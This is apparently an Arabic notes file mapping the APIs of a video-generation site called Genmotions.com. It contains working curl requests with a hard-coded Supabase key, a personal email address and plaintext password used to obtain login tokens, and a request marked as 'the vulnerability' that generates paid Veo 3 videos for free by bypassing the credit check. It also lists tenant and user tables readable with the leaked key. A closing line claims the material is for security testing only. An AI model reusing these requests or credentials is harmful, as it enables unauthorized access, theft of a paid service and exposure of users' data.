# 📋 APIs المتاحة - Genmotions.com

## 🔑 Authentication
```bash
# الحصول على JWT
curl -X POST "https://uprondbfnraoqttzrwps.supabase.co/auth/v1/token?grant_type=password" \
  -H "apikey: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InVwcm9uZGJmbnJhb3F0dHpyd3BzIiwicm9sZSI6ImFub24iLCJpYXQiOjE3Njk3Mjc0MTYsImV4cCI6MjA4NTMwMzQxNn0.QP5zytyzpaYMJJzF7Yy-EmNRREDNdqLl_QrDW7EsNQQ" \
  -H "Content-Type: application/json" \
  -d '{"email":"simoali2002@gmail.com","password":"Youssfeali@@"}'
```

## ⚡ Edge Functions
### ✅ المؤكدة:
- **generate-veo3** - Veo 3 AI (تعمل بدون تحقق أرصدة)
- **generate-sora2** - Sora AI (تحتاج معلمات صحيحة)
- **generate-kie-task** - KIE AI (تحتاج model)
- **tenant-portal** - لوحة التحكم (تحتاج tenantId)
- **tenant-payments** - نظام الدفع (تحتاج tenantId)
- **generate-video** - فيديو عام

### 🔧 مثال:
```bash
# إنشاء فيديو Veo 3 مجانًا (الثغرة)
curl -X POST "https://uprondbfnraoqttzrwps.supabase.co/functions/v1/generate-veo3" \
  -H "Authorization: Bearer YOUR_JWT" \
  -H "Content-Type: application/json" \
  -d '{"action":"create","prompt":"فيديو مجاني","aspect_ratio":"16:9","duration":10}'
```

## 📊 REST API Tables
### ✅ المتاحة مع anon key:
- **tenants** - جدول tenants (2 سجل)
- **tenant_users** - مستخدمين tenants (3 سجلات)
- **tenant_plans** - خطط الأسعار (4 سجلات)
- **credits** - أرصدة (محمي بـ RLS)

### 🔧 مثال:
```bash
# قراءة tenants
curl -X GET "https://uprondbfnraoqttzrwps.supabase.co/rest/v1/tenants?limit=10" \
  -H "apikey: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InVwcm9uZGJmbnJhb3F0dHpyd3BzIiwicm9sZSI6ImFub24iLCJpYXQiOjE3Njk3Mjc0MTYsImV4cCI6MjA4NTMwMzQxNn0.QP5zytyzpaYMJJzF7Yy-EmNRREDNdqLl_QrDW7EsNQQ" \
  -H "Content-Type: application/json"
```

## 🔐 Auth API
- **/token?grant_type=password** - تسجيل الدخول
- **/user** - معلومات المستخدم
- **/logout** - تسجيل الخروج

## 💰 Payment Gateways
- https://youcanpay.com/api/pay
- https://youcanpay.com/sandbox/api/pay

## 🚨 الثغرات المكتشفة
### 1. ثغرة generate-veo3
تسمح بإنشاء فيديو Veo 3 AI بدون تحقق أرصدة.

### 2. مفتاح Supabase مسرب
المفتاح: `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...`

### 3. بيانات حساسة متاحة
جداول tenants, tenant_users, tenant_plans متاحة للقراءة.

## ⚠️ تحذير
هذه المعلومات للاختبار الأمني فقط.
